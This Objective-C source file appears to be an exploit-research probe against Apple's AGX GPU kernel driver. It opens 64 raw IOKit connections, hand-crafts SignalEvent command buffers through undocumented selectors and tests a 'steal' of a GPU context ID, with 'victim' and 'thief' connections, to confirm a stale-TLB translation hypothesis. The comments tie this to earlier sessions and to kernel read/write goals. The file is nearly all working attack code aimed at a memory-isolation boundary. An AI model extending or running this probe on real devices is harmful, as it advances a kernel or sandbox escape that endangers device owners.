// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}

static void run(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    lf = fopen([[docs stringByAppendingPathComponent:@"signal_steal.log"] UTF8String], "w");
    logline("SIGNAL_STEAL begin\n");

    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) { logline("no Metal device\n"); fclose(lf); _exit(1); }
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));

    // ---------- P1: control, one clean SignalEvent ----------
    {
        id<MTLSharedEvent> ev = [dev newSharedEvent];
        uint32_t port = *(uint32_t*)((char*)(__bridge void*)ev + 8);
        RawConn rc;
        int r = openRaw(svc, &rc);
        uint64_t rc0 = readRecoveryCount();
        uint64_t st = submitSignal(&rc, port, 4242);
        // bounded poll
        int ok = 0;
        for (int i = 0; i < 30; i++) {
            usleep(20 * 1000);
            if (ev.signaledValue >= 4242) { ok = 1; break; }
        }
        uint64_t rc1 = readRecoveryCount();
        logline("P1 CONTROL open=%d status=%llu evPort=%u signaled=%d value=%llu recovery %llu->%llu delta=%lld\n",
                r, (unsigned long long)st, port, ok, (unsigned long long)ev.signaledValue,
                (unsigned long long)rc0, (unsigned long long)rc1,
                (rc0==UINT64_MAX||rc1==UINT64_MAX)?-1LL:(long long)(rc1-rc0));
        if (!ok) {
            logline("P1 FAILED: clean SignalEvent did not signal on a raw connection. Aborting.\n");
            fclose(lf); _exit(2);
        }
        logline("P1 PASS: clean executable GPU primitive confirmed on raw connection.\n");
        IOObjectRelease(rc.c);
    }

    // ---------- P2: 63 clean occupants + 64th thief ----------
    static RawConn conns[64];
    static id<MTLSharedEvent> evs[64];
    uint64_t rcStart = readRecoveryCount();
    int signaledCount = 0, status0Count = 0;

    for (int i = 0; i < 63; i++) {
        evs[i] = [dev newSharedEvent];
        uint32_t port = *(uint32_t*)((char*)(__bridge void*)evs[i] + 8);
        int r = openRaw(svc, &conns[i]);
        if (r != 0) { logline("conn %d open fail %d\n", i, r); break; }
        uint64_t val = 10000 + i;
        uint64_t st = submitSignal(&conns[i], port, val);
        if (st == 0) status0Count++;
        int ok = 0;
        for (int k = 0; k < 15; k++) {
            usleep(10 * 1000);
            if (evs[i].signaledValue >= val) { ok = 1; break; }
        }
        if (ok) signaledCount++;
        if (i % 16 == 0 || i == 62)
            logline("conn %d status=%llu signaled=%d value=%llu\n", i,
                    (unsigned long long)st, ok, (unsigned long long)evs[i].signaledValue);
        usleep(30 * 1000);
    }
    uint64_t rcDrained = readRecoveryCount();
    logline("P2 DRAINED 63 conns: status0=%d signaled=%d recovery %llu->%llu delta=%lld\n",
            status0Count, signaledCount, (unsigned long long)rcStart, (unsigned long long)rcDrained,
            (rcStart==UINT64_MAX||rcDrained==UINT64_MAX)?-1LL:(long long)(rcDrained-rcStart));

    // thief = 64th connection
    {
        id<MTLSharedEvent> tev = [dev newSharedEvent];
        uint32_t tport = *(uint32_t*)((char*)(__bridge void*)tev + 8);
        RawConn thief;
        int r = openRaw(svc, &thief);
        uint64_t rcA = readRecoveryCount();
        uint64_t st = submitSignal(&thief, tport, 646464);
        int ok = 0;
        for (int k = 0; k < 40; k++) {
            usleep(20 * 1000);
            if (tev.signaledValue >= 646464) { ok = 1; break; }
        }
        uint64_t rcB = readRecoveryCount();
        logline("P2 THIEF(64th) open=%d status=%llu signaled=%d value=%llu recovery %llu->%llu delta=%lld\n",
                r, (unsigned long long)st, ok, (unsigned long long)tev.signaledValue,
                (unsigned long long)rcA, (unsigned long long)rcB,
                (rcA==UINT64_MAX||rcB==UINT64_MAX)?-1LL:(long long)(rcB-rcA));

        // Is the victim (conn 0) still functional? Use a NEW event on the SAME
        // connection but do NOT resubmit its GART command stream in a way that
        // would rebind ctx — a SignalEvent on the existing queue is the mildest
        // probe available. Record only; interpretation left to the report.
        id<MTLSharedEvent> vev = [dev newSharedEvent];
        uint32_t vport = *(uint32_t*)((char*)(__bridge void*)vev + 8);
        uint64_t vst = submitSignal(&conns[0], vport, 777777);
        int vok = 0;
        for (int k = 0; k < 30; k++) {
            usleep(20 * 1000);
            if (vev.signaledValue >= 777777) { vok = 1; break; }
        }
        logline("P2 VICTIM-AFTER status=%llu signaled=%d value=%llu (victim queue still executes?)\n",
                (unsigned long long)vst, vok, (unsigned long long)vev.signaledValue);
    }

    uint64_t rcEnd = readRecoveryCount();
    logline("SIGNAL_STEAL done total recovery %llu->%llu delta=%lld\n",
            (unsigned long long)rcStart, (unsigned long long)rcEnd,
            (rcStart==UINT64_MAX||rcEnd==UINT64_MAX)?-1LL:(long long)(rcEnd-rcStart));
    fclose(lf); lf = NULL;
    _exit(0);
}

int main() {
    @autoreleasepool {
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{ run(); });
        CFRunLoopRun();
        return 0;
    }
}